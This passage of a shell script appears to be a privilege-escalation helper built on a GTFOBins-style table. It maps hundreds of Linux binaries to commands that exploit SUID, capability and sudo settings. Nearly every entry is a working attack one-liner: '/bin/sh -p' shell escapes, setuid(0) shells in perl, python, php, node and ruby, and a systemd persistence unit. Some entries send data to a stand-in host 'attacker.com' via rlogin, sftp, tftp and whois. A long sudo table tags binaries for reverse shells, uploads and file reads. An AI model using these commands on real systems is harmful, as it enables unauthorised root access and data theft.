    pdflatex) echo 'pdflatex --shell-escape '\''\\documentclass{article}\\begin{document}\\immediate\\write18{/bin/sh}\\end{document}'\''' ;;
    pdftex) echo 'pdftex --shell-escape '\''\\write18{/bin/sh}\\end'\''' ;;
    perf) echo 'perf stat /bin/sh -p' ;;
    perl) echo 'perl -ne print /path/to/input-file' ;;
    pexec) echo 'pexec /bin/sh -p' ;;
    pg) echo 'pg /etc/hosts
!/bin/sh' ;;
    php) echo 'php -r '\''system("/bin/sh -i");'\''' ;;
    pic) echo 'pic -U
.PS
sh X sh X' ;;
    pidstat) echo 'pidstat -e /bin/sh -p' ;;
    plymouth) echo 'plymouth ask-for-password --prompt=x --command='\''/bin/sh -p'\''' ;;
    pr) echo 'pr -T /path/to/input-file' ;;
    psftp) echo 'psftp
!/bin/sh' ;;
    psql) echo 'psql
\\! /bin/sh' ;;
    ptx) echo 'ptx -w 999 /path/to/input-file' ;;
    python) echo 'python -c '\''import os; os.execl("/bin/sh", "sh", "-p")'\''' ;;
    qpdf) echo 'qpdf --empty --add-attachment /path/to/input-file --key=x -- /path/to/output-file
qpdf --show-attachment=x /path/to/output-file' ;;
    rc) echo 'rc' ;;
    readelf) echo 'readelf -a @/path/to/input-file' ;;
    redis) echo 'redis-cli -h 127.0.0.1
config set dir /path/to/output-dir/
config set dbfilename output-file
set x "DATA"
save' ;;
    restic) echo 'RESTIC_PASSWORD_COMMAND='\''/bin/sh -p -c "/bin/sh -p 0<&2 1<&2"'\'' restic backup' ;;
    rev) echo 'rev /path/to/input-file | rev' ;;
    rlogin) echo 'rlogin -l DATA -p 12345 attacker.com' ;;
    rlwrap) echo 'rlwrap /bin/sh -p' ;;
    rsync) echo 'rsync -e '\''/bin/sh -p -c "/bin/sh -p 0<&2 1>&2"'\'' x:x' ;;
    rtorrent) echo 'echo '\''execute = /bin/sh,-p,-c,"/bin/sh -p </dev/tty >/dev/tty 2>/dev/tty"'\'' >~/.rtorrent.rc
rtorrent' ;;
    run-parts) echo 'run-parts --new-session --regex '\''^sh$'\'' /bin --arg='\''-p'\''' ;;
    runscript) echo 'echo '\''! exec /bin/sh'\'' >/path/to/temp-file
runscript /path/to/temp-file' ;;
    sash) echo 'sash' ;;
    scanmem) echo 'scanmem
shell /bin/sh' ;;
    scp) echo 'echo '\''exec /bin/sh 0<&2 1>&2'\'' >/path/to/temp-file
chmod +x /path/to/temp-file
scp -S /path/to/temp-file x x:' ;;
    script) echo 'script -q /dev/null' ;;
    scrot) echo 'scrot -e /bin/sh' ;;
    sed) echo 'sed -n '\''1e exec /bin/sh 1>&0'\'' /etc/hosts' ;;
    setarch) echo 'setarch -3 /bin/sh -p' ;;
    setcap) echo 'setcap cap_setuid+ep /path/to/command' ;;
    setfacl) echo 'setfacl -m u:$(id -un):rwx /path/to/input-file' ;;
    setlock) echo 'setlock - /bin/sh -p' ;;
    sftp) echo 'sftp user@attacker.com
!/bin/sh' ;;
    shred) echo 'shred -u /path/to/output-file' ;;
    shuf) echo 'shuf -z /path/to/input-file' ;;
    slsh) echo 'slsh -e '\''system("/bin/sh")'\''' ;;
    socat) echo 'socat - '\''exec:/bin/sh -p,pty,ctty,raw,echo=0'\''' ;;
    socket) echo 'socket -svp '\''/bin/sh -i'\'' 12345' ;;
    soelim) echo 'soelim /path/to/input-file' ;;
    softlimit) echo 'softlimit /bin/sh -p' ;;
    sort) echo 'sort -m /path/to/input-file' ;;
    split) echo 'split --filter='\''/bin/sh -i 0<&2 1>&2'\'' /etc/hosts' ;;
    sqlite3) echo 'sqlite3 /dev/null '\''.shell /bin/sh'\''' ;;
    ss) echo 'ss -a -F /path/to/input-file' ;;
    ssh) echo 'ssh localhost /bin/sh' ;;
    ssh-agent) echo 'ssh-agent /bin/sh -p' ;;
    ssh-keygen) echo 'ssh-keygen -D /path/to/lib.so' ;;
    ssh-keyscan) echo 'ssh-keyscan -f /path/to/input-file' ;;
    sshpass) echo 'sshpass /bin/sh -p' ;;
    start-stop-daemon) echo 'start-stop-daemon -S -x /bin/sh -- -p' ;;
    stdbuf) echo 'stdbuf -i0 /bin/sh -p' ;;
    strace) echo 'strace -o /dev/null /bin/sh -p' ;;
    strings) echo 'strings /path/to/input-file' ;;
    sysctl) echo 'sysctl '\''kernel.core_pattern=|/path/to/command'\''' ;;
    systemctl) echo 'echo '\''[Service]
Type=oneshot
ExecStart=/path/to/command
[Install]
WantedBy=multi-user.target'\'' >/path/to/temp-file.service
systemctl link /path/to/temp-file.service
systemctl enable --now /path/to/temp-file.service' ;;
    tac) echo 'tac -s '\''RANDOM'\'' /path/to/input-file' ;;
    tail) echo 'tail -c+0 /path/to/input-file' ;;
    tar) echo 'tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh' ;;
    task) echo 'task execute /bin/sh' ;;
    tasksh) echo 'tasksh
!/bin/sh' ;;
    tbl) echo 'tbl /path/to/input-file' ;;
    tclsh) echo 'tclsh' ;;
    tcpdump) echo 'tcpdump -ln -i lo -w /path/to/output-file -c 1 -Z user' ;;
    tcsh) echo 'tcsh -b' ;;
    tdbtool) echo 'tdbtool
! /bin/sh' ;;
    tee) echo 'echo DATA | tee /path/to/output-file' ;;
    telnet) echo 'telnet
!/bin/sh' ;;
    terraform) echo 'terraform console
file("/path/to/input-file")' ;;
    tex) echo 'tex --shell-escape '\''\\immediate\\write18{/bin/sh}'\''' ;;
    tftp) echo 'tftp attacker.com
get /path/to/input-file' ;;
    tic) echo 'tic -C /path/to/input-file' ;;
    time) echo 'time /bin/sh -p' ;;
    timeout) echo 'timeout 0 /bin/sh -p' ;;
    tmate) echo 'tmate -c /bin/sh' ;;
    tmux) echo 'tmux -c /bin/sh' ;;
    troff) echo 'troff /path/to/input-file' ;;
    ul) echo 'ul /path/to/input-file' ;;
    unexpand) echo 'unexpand -t999 /path/to/input-file' ;;
    uniq) echo 'uniq /path/to/input-file' ;;
    unshare) echo 'unshare -r /bin/sh' ;;
    unsquashfs) echo 'unsquashfs shell
./squashfs-root/sh -p' ;;
    unzip) echo 'unzip -K shell.zip
./sh -p' ;;
    update-alternatives) echo 'echo DATA >/path/to/temp-file
update-alternatives --force --install /path/to/output-file x /path/to/temp-file 0' ;;
    urlget) echo 'urlget - /path/to/input-file' ;;
    uuencode) echo 'uuencode /path/to/input-file /dev/stdout | uudecode' ;;
    varnishncsa) echo 'varnishncsa -g request -q '\''ReqURL ~ "/xxxxxxxxxx"'\'' -F '\''%{yyy}i'\'' -w /path/to/output-file' ;;
    vi) echo 'vi -c '\'':!/bin/sh'\'' /dev/null' ;;
    vigr) echo 'vigr' ;;
    vim) echo 'vim -c '\'':!/bin/sh'\'' /dev/null' ;;
    vipw) echo 'vipw' ;;
    w3m) echo 'w3m -dump /path/to/input-file' ;;
    watch) echo 'watch -x /bin/sh -p -c '\''reset; exec /bin/sh -p 1>&0 2>&0'\''' ;;
    wc) echo 'wc --files0-from /path/to/input-file' ;;
    wget) echo 'echo -e '\''#!/bin/sh -p\\n/bin/sh -p 1>&0'\'' >/path/to/temp-file
chmod +x /path/to/temp-file
wget --use-askpass=/path/to/temp-file 0' ;;
    whiptail) echo 'whiptail --textbox --scrolltext /path/to/input-file 0 0' ;;
    whois) echo 'whois -h attacker.com -p 12345 x' ;;
    wish) echo 'wish' ;;
    xargs) echo 'xargs -a /dev/null /bin/sh -p' ;;
    xdotool) echo 'xdotool exec --sync /bin/sh -p' ;;
    xmodmap) echo 'xmodmap -v /path/to/input-file' ;;
    xmore) echo 'xmore /path/to/input-file' ;;
    xpad) echo 'xpad -f /path/to/input-file' ;;
    xxd) echo 'xxd /path/to/input-file | xxd -r' ;;
    xz) echo 'xz -c /path/to/input-file | xz -d' ;;
    yash) echo 'yash' ;;
    zic) echo 'echo '\''Rule Jordan 0 1 xxx Jan lastSun 2 1:00d -'\'' >/path/to/temp-file
echo '\''Zone Test 2:00 Jordan CE%sT'\'' >>/path/to/temp-file
zic -d . -y /path/to/command /path/to/temp-file' ;;
    zip) echo 'zip /path/to/temp-file /etc/hosts -T -TT '\''/bin/sh #'\''' ;;
    zless) echo 'zless /path/to/input-file' ;;
    zsh) echo 'zsh' ;;
    zsoelim) echo 'zsoelim /path/to/input-file' ;;
  esac
}

# ========== CAPABILITIES LOOKUP ==========
is_cap_exploitable() {
  local b="$1"
  case "$b" in
    gzip) echo 'file-read|CAP_DAC_OVERRIDE'; return 0 ;;
    node) echo 'shell|CAP_SETUID'; return 0 ;;
    perl) echo 'shell|CAP_SETUID'; return 0 ;;
    php) echo 'shell,shell,shell,shell|CAP_SETUID;CAP_SETUID;CAP_SETUID;CAP_SETUID'; return 0 ;;
    python) echo 'library-load,shell|CAP_SETUID;CAP_SETUID'; return 0 ;;
    ruby) echo 'shell|CAP_SETUID'; return 0 ;;
    tclsh) echo 'library-load|'; return 0 ;;
    *) return 1 ;;
  esac
}

get_cap_exploit() {
  local b="$1"
  case "$b" in
    gzip) echo 'gzip -c /path/to/input-file | gzip -d' ;;
    node) echo 'node -e '\''process.setuid(0); require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'\''' ;;
    perl) echo 'perl -e '\''use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh"'\''' ;;
    php) echo 'php -r '\''posix_setuid(0); system("/bin/sh -i");'\''' ;;
    python) echo 'python -c '\''import os; os.setuid(0); os.execl("/bin/sh", "sh")'\''' ;;
    ruby) echo 'ruby -e '\''Process::Sys.setuid(0); exec "/bin/sh"'\''' ;;
    tclsh) echo 'tclsh
load /path/to/lib.so x' ;;
  esac
}

# ========== SUDO LOOKUP ==========
is_sudo_exploitable() {
  local b="$1"
  case "$b" in
    7z) echo 'file-read'; return 0 ;;
    R) echo 'shell'; return 0 ;;
    aa-exec) echo 'shell'; return 0 ;;
    ab) echo 'download,upload'; return 0 ;;
    acr) echo 'command'; return 0 ;;
    alpine) echo 'file-read'; return 0 ;;
    ansible-playbook) echo 'shell'; return 0 ;;
    ansible-test) echo 'shell'; return 0 ;;
    aoss) echo 'shell'; return 0 ;;
    apache2) echo 'file-read,file-read'; return 0 ;;
    apache2ctl) echo 'file-read'; return 0 ;;
    apt-get) echo 'inherit,shell,shell'; return 0 ;;
    aptitude) echo 'inherit'; return 0 ;;
    ar) echo 'file-read'; return 0 ;;
    arch-nspawn) echo 'shell'; return 0 ;;
    aria2c) echo 'command,command,download,file-read'; return 0 ;;
    arj) echo 'file-read,file-write'; return 0 ;;
    arp) echo 'file-read'; return 0 ;;
    as) echo 'file-read'; return 0 ;;
    ascii-xfr) echo 'file-read'; return 0 ;;
    ascii85) echo 'file-read'; return 0 ;;
    ash) echo 'file-write,shell'; return 0 ;;
    aspell) echo 'file-read,file-read'; return 0 ;;
    asterisk) echo 'shell'; return 0 ;;
    at) echo 'command,shell'; return 0 ;;
    atobm) echo 'file-read'; return 0 ;;
    autoconf) echo 'shell'; return 0 ;;
    autoheader) echo 'shell'; return 0 ;;
    autoreconf) echo 'shell'; return 0 ;;
    aws) echo 'file-read,inherit'; return 0 ;;
    base32) echo 'file-read'; return 0 ;;
    base58) echo 'file-read'; return 0 ;;
    base64) echo 'file-read'; return 0 ;;
    basenc) echo 'file-read'; return 0 ;;
    basez) echo 'file-read'; return 0 ;;
    bash) echo 'download,download,file-read,file-read,file-write,file-write,library-load,reverse-shell,shell,upload,upload'; return 0 ;;
    bashbug) echo 'inherit'; return 0 ;;
    batcat) echo 'inherit'; return 0 ;;
    bbot) echo 'file-read'; return 0 ;;
    bc) echo 'file-read'; return 0 ;;
    bconsole) echo 'file-read,shell'; return 0 ;;
    borg) echo 'shell'; return 0 ;;
    bpftrace) echo 'shell,shell,shell'; return 0 ;;
    bridge) echo 'file-read'; return 0 ;;
    bundle) echo 'inherit,inherit,shell,shell,shell'; return 0 ;;
    busctl) echo 'inherit,shell,shell'; return 0 ;;
    busybox) echo 'inherit,inherit,reverse-shell,upload'; return 0 ;;
    byebug) echo 'inherit'; return 0 ;;
    bzip2) echo 'file-read'; return 0 ;;
    cabal) echo 'shell'; return 0 ;;
    cancel) echo 'upload'; return 0 ;;
    capsh) echo 'shell'; return 0 ;;
    cargo) echo 'inherit'; return 0 ;;
    cat) echo 'file-read'; return 0 ;;
    cdist) echo 'shell'; return 0 ;;
    certbot) echo 'shell'; return 0 ;;
    chattr) echo 'privilege-escalation'; return 0 ;;
    check_by_ssh) echo 'shell'; return 0 ;;
    check_cups) echo 'file-read'; return 0 ;;
    check_log) echo 'file-read,file-write'; return 0 ;;
    check_memory) echo 'file-read'; return 0 ;;
    check_raid) echo 'file-read'; return 0 ;;
    check_ssl_cert) echo 'shell'; return 0 ;;
    check_statusfile) echo 'file-read'; return 0 ;;
    chmod) echo 'privilege-escalation'; return 0 ;;
    choom) echo 'shell'; return 0 ;;
    chown) echo 'privilege-escalation'; return 0 ;;
    chroot) echo 'shell'; return 0 ;;
    chrt) echo 'shell'; return 0 ;;
    clamscan) echo 'file-read'; return 0 ;;
    clisp) echo 'shell'; return 0 ;;
    cmake) echo 'file-read,shell'; return 0 ;;
    cmp) echo 'file-read'; return 0 ;;
    cobc) echo 'shell'; return 0 ;;
    code) echo 'download'; return 0 ;;
    codex) echo 'shell'; return 0 ;;
    column) echo 'file-read'; return 0 ;;
    comm) echo 'file-read'; return 0 ;;
    composer) echo 'shell'; return 0 ;;
    cowsay) echo 'inherit'; return 0 ;;
    cowthink) echo 'inherit'; return 0 ;;
    cp) echo 'file-read,file-write,privilege-escalation,privilege-escalation'; return 0 ;;
    cpio) echo 'file-read,file-read,file-write,shell'; return 0 ;;
    cpulimit) echo 'shell'; return 0 ;;
    crash) echo 'command,inherit'; return 0 ;;
    crontab) echo 'command,inherit'; return 0 ;;
    csh) echo 'file-write,shell'; return 0 ;;
    csplit) echo 'file-read,file-write'; return 0 ;;
    csvtool) echo 'file-read,file-write,shell'; return 0 ;;
    ctr) echo 'shell'; return 0 ;;
    cupsfilter) echo 'file-read'; return 0 ;;
    curl) echo 'download,file-read,file-write,library-load,upload,upload,upload'; return 0 ;;
    cut) echo 'file-read'; return 0 ;;
    dash) echo 'file-write,shell'; return 0 ;;
    date) echo 'file-read'; return 0 ;;
    dc) echo 'shell'; return 0 ;;
    dd) echo 'file-read,file-write'; return 0 ;;
    debugfs) echo 'shell'; return 0 ;;
    dhclient) echo 'shell'; return 0 ;;
    dialog) echo 'file-read'; return 0 ;;
    diff) echo 'file-read,file-read'; return 0 ;;
    dig) echo 'file-read'; return 0 ;;
    distcc) echo 'shell'; return 0 ;;
    dmesg) echo 'file-read,inherit'; return 0 ;;
    dmsetup) echo 'shell'; return 0 ;;
    dnf) echo 'command'; return 0 ;;
    dnsmasq) echo 'command'; return 0 ;;
    doas) echo 'shell'; return 0 ;;
    docker) echo 'file-read,file-write,shell,shell'; return 0 ;;
    dos2unix) echo 'file-read,file-write'; return 0 ;;
    dosbox) echo 'file-read,file-read,file-write'; return 0 ;;
    dotnet) echo 'file-read,shell'; return 0 ;;
    dpkg) echo 'inherit,shell'; return 0 ;;
    dstat) echo 'inherit'; return 0 ;;
    dvips) echo 'shell'; return 0 ;;
    easyrsa) echo 'shell'; return 0 ;;
    eb) echo 'inherit'; return 0 ;;
    ed) echo 'file-read,file-write,shell'; return 0 ;;
    efax) echo 'file-read'; return 0 ;;
    egrep) echo 'file-read'; return 0 ;;
    elvish) echo 'file-read,file-write,shell'; return 0 ;;
    emacs) echo 'file-read,file-write,shell'; return 0 ;;
    enscript) echo 'shell'; return 0 ;;
    env) echo 'shell'; return 0 ;;
    eqn) echo 'file-read'; return 0 ;;
    espeak) echo 'file-read'; return 0 ;;
    ex) echo 'inherit,shell'; return 0 ;;
    exiftool) echo 'file-read,file-write,file-write,file-write,file-write'; return 0 ;;
    expand) echo 'file-read'; return 0 ;;
    expect) echo 'file-read,shell'; return 0 ;;
    facter) echo 'inherit,inherit'; return 0 ;;
    fail2ban-client) echo 'command,command'; return 0 ;;
    fastfetch) echo 'command,file-read,shell'; return 0 ;;
    ffmpeg) echo 'library-load'; return 0 ;;
    fgrep) echo 'file-read'; return 0 ;;
    file) echo 'file-read,file-read'; return 0 ;;
    find) echo 'file-read,file-write,shell'; return 0 ;;
    finger) echo 'download,upload'; return 0 ;;
    firejail) echo 'shell'; return 0 ;;
    fish) echo 'shell'; return 0 ;;
    flock) echo 'shell'; return 0 ;;
    fmt) echo 'file-read,file-read'; return 0 ;;
    fold) echo 'file-read'; return 0 ;;
    forge) echo 'shell'; return 0 ;;
    fping) echo 'file-read'; return 0 ;;
    ftp) echo 'download,shell,upload'; return 0 ;;
    fzf) echo 'command,shell'; return 0 ;;
    gawk) echo 'bind-shell,file-read,file-write,reverse-shell,shell'; return 0 ;;
    gcc) echo 'file-read,file-read,file-write,shell'; return 0 ;;
    gcloud) echo 'inherit'; return 0 ;;
    gcore) echo 'file-read'; return 0 ;;
    gdb) echo 'file-write'; return 0 ;;
    gem) echo 'inherit,inherit,inherit,shell'; return 0 ;;
    genie) echo 'shell'; return 0 ;;
    genisoimage) echo 'file-read,file-read'; return 0 ;;
    getent) echo 'privilege-escalation'; return 0 ;;
    ghc) echo 'shell'; return 0 ;;
    ghci) echo 'shell'; return 0 ;;
    ginsh) echo 'shell'; return 0 ;;
    git) echo 'file-read,file-write,inherit,inherit,shell,shell,shell'; return 0 ;;
    gnuplot) echo 'shell'; return 0 ;;
    go) echo 'bind-shell,file-read,file-write,reverse-shell,shell'; return 0 ;;
    grc) echo 'shell'; return 0 ;;
    grep) echo 'file-read'; return 0 ;;
    gtester) echo 'file-write,shell'; return 0 ;;
    guile) echo 'shell'; return 0 ;;
    gzip) echo 'file-read'; return 0 ;;
    hashcat) echo 'file-write'; return 0 ;;
    head) echo 'file-read'; return 0 ;;
    hexdump) echo 'file-read'; return 0 ;;
    hg) echo 'shell'; return 0 ;;
    highlight) echo 'file-read'; return 0 ;;
    hping3) echo 'shell,upload'; return 0 ;;
    iconv) echo 'file-read,file-write'; return 0 ;;
    iftop) echo 'shell'; return 0 ;;
    install) echo 'privilege-escalation'; return 0 ;;
    ionice) echo 'shell'; return 0 ;;
    ip) echo 'file-read,shell,shell'; return 0 ;;
    iptables-save) echo 'file-write'; return 0 ;;
    ispell) echo 'shell'; return 0 ;;
    java) echo 'shell'; return 0 ;;
    jjs) echo 'download,file-read,file-write,reverse-shell,shell'; return 0 ;;
    joe) echo 'shell'; return 0 ;;
    join) echo 'file-read'; return 0 ;;
    journalctl) echo 'inherit'; return 0 ;;
    jq) echo 'file-read'; return 0 ;;
    jrunscript) echo 'download,file-read,file-write,reverse-shell,shell'; return 0 ;;
    jshell) echo 'file-read,file-write,shell'; return 0 ;;
    jtag) echo 'shell'; return 0 ;;
    julia) echo 'download,file-read,file-write,reverse-shell,shell'; return 0 ;;
    ksshell) echo 'file-read'; return 0 ;;
    ksu) echo 'shell'; return 0 ;;
    kubectl) echo 'shell,upload'; return 0 ;;
    last) echo 'file-read'; return 0 ;;
    latex) echo 'file-read,file-write,shell'; return 0 ;;
    latexmk) echo 'file-read'; return 0 ;;
    ld.so) echo 'shell'; return 0 ;;
    ldconfig) echo 'library-load'; return 0 ;;
    less) echo 'command,file-read,file-read,file-read,file-write,inherit,shell,shell,shell'; return 0 ;;
    lftp) echo 'shell'; return 0 ;;
    links) echo 'file-read'; return 0 ;;
    ln) echo 'privilege-escalation'; return 0 ;;
    loginctl) echo 'shell'; return 0 ;;
    logrotate) echo 'file-read,file-write,shell'; return 0 ;;
    logsave) echo 'shell'; return 0 ;;
    look) echo 'file-read'; return 0 ;;
    lp) echo 'upload'; return 0 ;;
    ltrace) echo 'file-read,file-write,shell'; return 0 ;;
    lua) echo 'bind-shell,download,file-read,file-write,reverse-shell,shell,upload'; return 0 ;;
    lwp-download) echo 'download,file-read,file-write,file-write'; return 0 ;;
    lwp-request) echo 'file-read'; return 0 ;;
    lxd) echo 'shell,shell'; return 0 ;;
    m4) echo 'command,file-read,shell'; return 0 ;;
    mail) echo 'shell,shell'; return 0 ;;
    make) echo 'file-read,file-write,shell'; return 0 ;;
    man) echo 'file-read,inherit,shell'; return 0 ;;
    mawk) echo 'file-read,file-write,shell'; return 0 ;;
    minicom) echo 'shell,shell'; return 0 ;;
    more) echo 'file-read,shell'; return 0 ;;
    mosh-server) echo 'shell'; return 0 ;;
    mosquitto) echo 'file-read'; return 0 ;;
    mount) echo 'privilege-escalation'; return 0 ;;
    msfconsole) echo 'inherit'; return 0 ;;
    msgattrib) echo 'file-read'; return 0 ;;
    msgcat) echo 'file-read'; return 0 ;;
    msgconv) echo 'file-read'; return 0 ;;
    msgfilter) echo 'file-read,shell'; return 0 ;;
    msgmerge) echo 'file-read'; return 0 ;;
    msguniq) echo 'file-read'; return 0 ;;
    mtr) echo 'file-read'; return 0 ;;
    multitime) echo 'shell'; return 0 ;;
    mutt) echo 'file-read'; return 0 ;;
    mv) echo 'file-write,privilege-escalation'; return 0 ;;
    mypy) echo 'file-read,file-write'; return 0 ;;
    mysql) echo 'library-load,shell'; return 0 ;;
    nano) echo 'file-read,file-write,shell,shell'; return 0 ;;
    nasm) echo 'file-read'; return 0 ;;
    nc) echo 'bind-shell,download,download,reverse-shell,upload,upload'; return 0 ;;
    ncdu) echo 'shell'; return 0 ;;
    ncftp) echo 'shell'; return 0 ;;
    neofetch) echo 'file-read,shell'; return 0 ;;
    nft) echo 'file-read'; return 0 ;;
    nginx) echo 'download,library-load,upload'; return 0 ;;
    nice) echo 'shell'; return 0 ;;
    nl) echo 'file-read'; return 0 ;;
    nm) echo 'file-read'; return 0 ;;
    nmap) echo 'file-read,file-write'; return 0 ;;
    node) echo 'bind-shell,download,file-read,file-write,reverse-shell,shell,upload'; return 0 ;;
    nohup) echo 'command,shell'; return 0 ;;
    npm) echo 'shell,shell,shell'; return 0 ;;
    nroff) echo 'file-read,shell'; return 0 ;;
    nsenter) echo 'shell'; return 0 ;;
    ntpdate) echo 'file-read'; return 0 ;;
    octave) echo 'file-read,file-write,shell'; return 0 ;;
    od) echo 'file-read'; return 0 ;;
    opencode) echo 'command'; return 0 ;;
    openssl) echo 'download,file-read,file-write,file-write,library-load,reverse-shell,upload'; return 0 ;;
    openvpn) echo 'file-read,shell'; return 0 ;;
    openvt) echo 'command'; return 0 ;;
    opkg) echo 'shell'; return 0 ;;
    pandoc) echo 'file-read,file-write'; return 0 ;;
    passwd) echo 'privilege-escalation'; return 0 ;;
    paste) echo 'file-read'; return 0 ;;
    pax) echo 'file-read'; return 0 ;;
    pdflatex) echo 'file-read,file-write,shell'; return 0 ;;
    pdftex) echo 'shell'; return 0 ;;
    perf) echo 'shell'; return 0 ;;
    perl) echo 'download,file-read,reverse-shell,shell,shell,upload'; return 0 ;;
    perlbug) echo 'shell'; return 0 ;;
    pexec) echo 'shell'; return 0 ;;
    pg) echo 'file-read,shell'; return 0 ;;
    php) echo 'command,command,command,download,file-read,file-write,reverse-shell,shell,shell,shell,shell,upload'; return 0 ;;
    pic) echo 'file-read,shell'; return 0 ;;
    pidstat) echo 'shell'; return 0 ;;
    pkexec) echo 'shell'; return 0 ;;
    pkg) echo 'command'; return 0 ;;
    plymouth) echo 'shell'; return 0 ;;
    podman) echo 'shell'; return 0 ;;
    posh) echo 'shell'; return 0 ;;
    pr) echo 'file-read'; return 0 ;;
    procmail) echo 'command'; return 0 ;;
    pry) echo 'inherit'; return 0 ;;
    psftp) echo 'shell'; return 0 ;;
    psql) echo 'inherit,shell'; return 0 ;;
    ptx) echo 'file-read'; return 0 ;;
    puppet) echo 'file-read,file-write,shell'; return 0 ;;
    pwsh) echo 'file-write,shell'; return 0 ;;
    pygmentize) echo 'file-read'; return 0 ;;
    pyright) echo 'file-read,file-read,file-read'; return 0 ;;
    python) echo 'download,file-read,file-write,library-load,reverse-shell,shell,upload,upload'; return 0 ;;
    qpdf) echo 'file-read'; return 0 ;;
    rake) echo 'file-read'; return 0 ;;
    ranger) echo 'shell'; return 0 ;;
    rc) echo 'shell'; return 0 ;;
    readelf) echo 'file-read'; return 0 ;;
    redcarpet) echo 'file-read'; return 0 ;;
    redis) echo 'file-write'; return 0 ;;
    restic) echo 'command,command,shell,shell,upload'; return 0 ;;
    rev) echo 'file-read'; return 0 ;;
    rlogin) echo 'upload'; return 0 ;;
    rlwrap) echo 'file-write,shell'; return 0 ;;
    rpm) echo 'command'; return 0 ;;
    rsync) echo 'shell'; return 0 ;;
    rsyslogd) echo 'command'; return 0 ;;
    rtorrent) echo 'shell'; return 0 ;;
    ruby) echo 'download,file-read,file-write,library-load,reverse-shell,shell,upload'; return 0 ;;
    run-mailcap) echo 'inherit,inherit'; return 0 ;;
    run-parts) echo 'shell,shell'; return 0 ;;
    runscript) echo 'shell'; return 0 ;;
    rustc) echo 'file-read,file-write,inherit'; return 0 ;;
    rustdoc) echo 'file-read,file-write'; return 0 ;;
    rustfmt) echo 'file-read'; return 0 ;;
    rustup) echo 'command,shell'; return 0 ;;
    sash) echo 'shell'; return 0 ;;
    scanmem) echo 'shell'; return 0 ;;
    scp) echo 'download,shell,shell,upload'; return 0 ;;
    screen) echo 'file-write,file-write,shell'; return 0 ;;
    script) echo 'file-write,shell'; return 0 ;;
    scrot) echo 'shell'; return 0 ;;
    sed) echo 'file-read,file-write,shell,shell'; return 0 ;;
    service) echo 'shell'; return 0 ;;
    setarch) echo 'shell'; return 0 ;;
    setcap) echo 'privilege-escalation'; return 0 ;;
    setfacl) echo 'privilege-escalation'; return 0 ;;
    setlock) echo 'shell'; return 0 ;;
    sftp) echo 'download,shell,upload'; return 0 ;;
    sg) echo 'shell'; return 0 ;;
    shred) echo 'file-write'; return 0 ;;
    shuf) echo 'file-read,file-write'; return 0 ;;
    slsh) echo 'shell'; return 0 ;;
    smbclient) echo 'download,shell,upload'; return 0 ;;
    snap) echo 'command'; return 0 ;;
    socat) echo 'bind-shell,download,file-read,file-write,reverse-shell,shell,upload'; return 0 ;;
    socket) echo 'bind-shell,reverse-shell'; return 0 ;;
    soelim) echo 'file-read'; return 0 ;;
    softlimit) echo 'shell'; return 0 ;;
    sort) echo 'file-read,file-write'; return 0 ;;
    split) echo 'file-read,file-write,shell'; return 0 ;;
    sqlite3) echo 'file-read,file-write,shell'; return 0 ;;
    ss) echo 'file-read'; return 0 ;;
    ssh) echo 'download,file-read,shell,shell,shell,upload'; return 0 ;;
    ssh-agent) echo 'shell'; return 0 ;;
    ssh-copy-id) echo 'file-read,file-write'; return 0 ;;
    ssh-keygen) echo 'library-load'; return 0 ;;
    ssh-keyscan) echo 'file-read'; return 0 ;;
    sshfs) echo 'command,shell'; return 0 ;;
    sshpass) echo 'shell'; return 0 ;;
    sshuttle) echo 'shell'; return 0 ;;
    start-stop-daemon) echo 'shell'; return 0 ;;
    stdbuf) echo 'shell'; return 0 ;;
    strace) echo 'file-write,shell'; return 0 ;;
    strings) echo 'file-read'; return 0 ;;
    su) echo 'shell'; return 0 ;;
    sudo) echo 'shell'; return 0 ;;
    sysctl) echo 'command,file-read'; return 0 ;;
    systemctl) echo 'inherit,shell,shell'; return 0 ;;
    systemd-resolve) echo 'inherit'; return 0 ;;
    systemd-run) echo 'command,shell,shell'; return 0 ;;
    tac) echo 'file-read'; return 0 ;;
    tail) echo 'file-read'; return 0 ;;
    tailscale) echo 'upload'; return 0 ;;
    tar) echo 'download,file-read,file-write,shell,shell,shell,upload'; return 0 ;;
    task) echo 'shell'; return 0 ;;
    taskset) echo 'shell'; return 0 ;;
    tasksh) echo 'shell'; return 0 ;;
    tbl) echo 'file-read'; return 0 ;;
    tclsh) echo 'library-load,reverse-shell,shell'; return 0 ;;
    tcpdump) echo 'command,command,file-write'; return 0 ;;
    tcsh) echo 'file-write,shell'; return 0 ;;
    tdbtool) echo 'shell'; return 0 ;;
    tee) echo 'file-write'; return 0 ;;
    telnet) echo 'reverse-shell,shell'; return 0 ;;
    terraform) echo 'file-read'; return 0 ;;
    tex) echo 'shell'; return 0 ;;
    tftp) echo 'download,upload'; return 0 ;;
    tic) echo 'file-read'; return 0 ;;
    time) echo 'shell'; return 0 ;;
    timedatectl) echo 'inherit'; return 0 ;;
    timeout) echo 'shell'; return 0 ;;
    tmate) echo 'shell'; return 0 ;;
    tmux) echo 'file-read,shell,shell'; return 0 ;;
    top) echo 'shell'; return 0 ;;
    torify) echo 'shell'; return 0 ;;
    torsocks) echo 'shell'; return 0 ;;
    troff) echo 'file-read'; return 0 ;;
    tsc) echo 'file-read,file-write'; return 0 ;;
    ul) echo 'file-read'; return 0 ;;
    unexpand) echo 'file-read'; return 0 ;;
    uniq) echo 'file-read'; return 0 ;;
    unshare) echo 'shell'; return 0 ;;
    unsquashfs) echo 'privilege-escalation'; return 0 ;;
    unzip) echo 'privilege-escalation'; return 0 ;;
    update-alternatives) echo 'file-write'; return 0 ;;
    urlget) echo 'file-read'; return 0 ;;
    uuencode) echo 'file-read'; return 0 ;;
    uv) echo 'shell'; return 0 ;;
    valgrind) echo 'shell'; return 0 ;;
    varnishncsa) echo 'file-write'; return 0 ;;
    vi) echo 'file-read,file-write,shell,shell,shell,shell'; return 0 ;;
    vigr) echo 'inherit'; return 0 ;;
    vim) echo 'file-read,file-write,shell'; return 0 ;;
    vipw) echo 'inherit'; return 0 ;;
    virsh) echo 'command,file-write,file-write'; return 0 ;;
    w3m) echo 'file-read'; return 0 ;;
    wall) echo 'file-read'; return 0 ;;
    watch) echo 'shell,shell'; return 0 ;;
    wc) echo 'file-read'; return 0 ;;
    wg-quick) echo 'shell'; return 0 ;;
    wget) echo 'download,file-read,file-write,shell,upload,upload'; return 0 ;;
    whiptail) echo 'file-read'; return 0 ;;
    whois) echo 'download,upload'; return 0 ;;
    wish) echo 'inherit'; return 0 ;;
